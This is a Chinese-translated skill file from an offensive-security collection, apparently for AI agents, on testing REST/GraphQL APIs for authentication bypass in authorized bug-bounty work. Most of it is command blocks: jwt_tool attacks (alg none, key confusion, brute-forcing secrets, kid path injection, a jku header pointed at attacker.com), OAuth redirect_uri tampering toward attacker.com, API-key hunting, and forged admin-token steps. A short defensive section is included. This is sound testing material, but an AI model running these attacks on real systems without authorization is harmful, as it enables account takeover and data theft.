---
name: api-authentication-bypass
title: API 认证绕过
description: 测试 API 中的认证与授权绕过漏洞，包括 JWT 操纵、OAuth2 缺陷、API 密钥泄露、失效的认证以及令牌伪造。当评估 REST/GraphQL API 的访问控制弱点、会话管理缺陷或凭据处理问题时，使用本技能。涵盖 JWT 算法混淆、OAuth 重定向操纵与速率限制绕过。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [api-security, jwt, oauth, authentication-bypass, token-forgery, api-key, broken-auth, bug-bounty]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/api-authentication-bypass/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# API 认证绕过

## 使用场景
- 当测试 API 的认证弱点时
- 当使用 JWT 令牌进行会话管理时
- 当实现了 OAuth2/OpenID Connect 流程时
- 当使用 API 密钥进行认证/授权时
- 当测试失效的认证模式时


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别认证机制

```bash
# 确定 API 使用哪种认证机制：
# 1. JWT 令牌（Authorization: Bearer eyJ...）
# 2. API 密钥（X-API-Key: xxx, ?api_key=xxx）
# 3. OAuth2 令牌
# 4. 会话 Cookie
# 5. Basic 认证（Authorization: Basic base64）
# 6. HMAC 签名

# 检查请求头与响应
curl -v https://api.target.com/v1/me 2>&1 | grep -i "auth\|cookie\|token\|key"
```

### 阶段 2：JWT 令牌攻击

```bash
# 不验证签名直接解码 JWT
echo "eyJ0eXAi..." | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# jwt_tool —— 全面的 JWT 测试
pip install jwt_tool

# 攻击 1：算法混淆（alg: none）
python3 jwt_tool.py <TOKEN> -X a
# 剥离签名，将算法设置为 "none"

# 攻击 2：HMAC/RSA 混淆（CVE-2016-10555）
# 如果服务器使用 RS256，尝试以公钥作为密钥的 HS256
python3 jwt_tool.py <TOKEN> -X k -pk public_key.pem

# 攻击 3：暴力破解弱密钥
python3 jwt_tool.py <TOKEN> -C -d /usr/share/wordlists/rockyou.txt

# 攻击 4：JWK 头部注入
python3 jwt_tool.py <TOKEN> -X i

# 攻击 5：修改声明
python3 jwt_tool.py <TOKEN> -T
# 将 "role": "user" → "role": "admin"
# 将 "sub": "1337" → "sub": "1"（管理员用户）
# 将 "exp" 改为很远的未来

# 攻击 6：kid 参数注入
# 如果 kid 指向文件路径：
python3 jwt_tool.py <TOKEN> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
# 以空字符串签名（/dev/null 的内容）

# 攻击 7：jku/x5u 头部操纵
# 指向攻击者控制的 JWKS 端点
python3 jwt_tool.py <TOKEN> -X s -ju "https://attacker.com/.well-known/jwks.json"
```

### 阶段 3：OAuth2 与 OpenID Connect 攻击

```bash
# 攻击 1：重定向 URI 操纵
# 原始：/authorize?redirect_uri=https://app.com/callback
# 篡改：/authorize?redirect_uri=https://attacker.com/steal
# 绕过：/authorize?redirect_uri=https://app.com.attacker.com/
# 绕过：/authorize?redirect_uri=https://app.com/callback/../../../attacker

# 攻击 2：state 参数缺失/弱
# 如果没有 state 参数 → 对 OAuth 流程发起 CSRF 攻击
# 如果 state 可预测 → 绕过 CSRF 防护

# 攻击 3：授权码重用
# 同一授权码使用两次 —— 如果仍然有效，则存在漏洞

# 攻击 4：作用域提升
/authorize?scope=read → /authorize?scope=read+write+admin

# 攻击 5：PKCE 绕过（针对移动端/SPA 应用）
# 从令牌请求中移除 code_verifier
# 尝试在授权请求中不带 code_challenge

# 攻击 6：通过 Referer 泄露令牌
# 检查访问令牌是否出现在发往第三方资源的 Referer 头中

# 攻击 7：客户端凭据填充
# 尝试公共客户端的常见 client_secret 值
```

### 阶段 4：API 密钥测试

```bash
# 检查 API 密钥泄露：
# 1. 客户端 JavaScript
grep -r "api_key\|apiKey\|api-key\|x-api-key" *.js

# 2. GitHub/公开仓库
# 在 GitHub 搜索："target.com" AND ("api_key" OR "apiKey" OR "secret")

# 3. 移动应用反编译
apktool d target.apk
grep -r "api" target/smali/ target/res/

# 测试 API 密钥权限：
# 你能访问管理端点吗？
curl -H "X-API-Key: $APIKEY" https://api.target.com/admin/users

# 你能访问其他租户的数据吗？
curl -H "X-API-Key: $APIKEY" https://api.target.com/tenants/OTHER_ID/data

# 速率限制是按密钥还是全局？
for i in $(seq 1 1000); do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -H "X-API-Key: $APIKEY" https://api.target.com/endpoint
done | sort | uniq -c
```

### 阶段 5：失效的认证模式

```bash
# 测试：完全移除认证头
curl https://api.target.com/v1/admin/users  # 无认证头

# 测试：空认证值
curl -H "Authorization: " https://api.target.com/v1/me
curl -H "Authorization: Bearer " https://api.target.com/v1/me
curl -H "Authorization: Bearer null" https://api.target.com/v1/me

# 测试：旧/已吊销的令牌仍然有效
# 1. 获取令牌，2. 登出，3. 使用旧令牌

# 测试：令牌未经验证
curl -H "Authorization: Bearer ANYTHING_HERE" https://api.target.com/v1/me

# 测试：密码重置令牌重用
# 使用密码重置令牌 → 修改密码 → 再次使用同一令牌

# 测试：账户锁定绕过
# 在不同用户之间轮换，或使用不同的 IP 地址

# 测试：注册缺陷
# 使用 admin@target.com（管理员邮箱）注册
# 使用不同大小写的已存在用户名注册
```


## 🔵 蓝队检测
- **JWT 验证**：始终在服务端验证签名，拒绝 `alg: none`
- **令牌过期**：短生命周期令牌（访问令牌 15 分钟，刷新令牌 7 天）
- **密钥轮换**：定期轮换 JWT 签名密钥
- **OAuth**：对照严格的白名单验证 redirect_uri（精确匹配）
- **速率限制**：对认证端点实施按用户/按 IP 的速率限制
- **令牌吊销**：为已吊销的令牌维护黑名单

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| JWT | JSON Web Token —— 自包含的认证令牌 |
| 算法混淆 | 切换 JWT 算法以绕过签名验证 |
| OAuth2 | 用于委托访问的授权框架 |
| PKCE | Proof Key for Code Exchange —— 防止授权码被拦截 |
| BOLA | Broken Object Level Authorization —— OWASP API #1 |
| 令牌伪造 | 在没有签名密钥的情况下创建看似有效的令牌 |

## 输出格式
```
API 认证绕过报告
=================================
标题：JWT 算法混淆导致管理员访问
严重程度：严重（CVSS 9.8）
端点：任意需要认证的端点
认证机制：JWT (RS256)

复现步骤：
1. 从 /.well-known/jwks.json 获取公钥
2. 创建头部为 {"alg":"HS256","typ":"JWT"} 的 JWT
3. 设置载荷：{"sub":"1","role":"admin","exp":9999999999}
4. 以 RSA 公钥作为 HMAC 密钥，用 HS256 进行签名
5. 使用伪造的令牌 → 获得完整管理员访问权限

影响：
- 完全绕过认证
- 任何用户都可以伪造管理员令牌
- 无需有效凭据即可访问完整 API
```


## 💰 行业赏金支付统计（2024-2025）

| 公司/平台 | 支付总额 | 单笔最高 | 年份 |
|-----------------|------------|---------------|------|
| **Google VRP** | $17.1M | $250,000（CVE-2025-4609 Chrome 沙箱逃逸） | 2025 |
| **Microsoft** | $16.6M | （未披露） | 2024 |
| **Google VRP** | $11.8M | $100,115（Chrome MiraclePtr 绕过） | 2024 |
| **HackerOne（所有项目）** | $81M | $100,050（某加密公司） | 2025 |
| **Meta/Facebook** | $2.3M | 最高 $300K（移动端代码执行） | 2024 |
| **Crypto.com (HackerOne)** | $2M 项目 | 最高 $2M | 2024 |
| **1Password (Bugcrowd)** | 最高 $1M | $1M（Bugcrowd 史上最高） | 2024 |
| **Samsung** | 最高 $1M | $1M（严重移动端缺陷） | 2025 |

**关键结论**：仅 Google 一家在 2025 年就支付了 $17.1M —— 同比增长 40%。Microsoft 支付了 $16.6M。
行业支付在增加，而非减少。HackerOne 上严重漏洞的平均赏金：$3,700（2023 年）。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP API Security：[API2:2023 失效的认证](https://owasp.org/API-Security/)
- JWT.io：[JWT 简介](https://jwt.io/introduction)
- PortSwigger：[JWT 攻击](https://portswigger.net/web-security/jwt)
- PayloadAllTheThings：[JWT 攻击](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/api-authentication-bypass/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
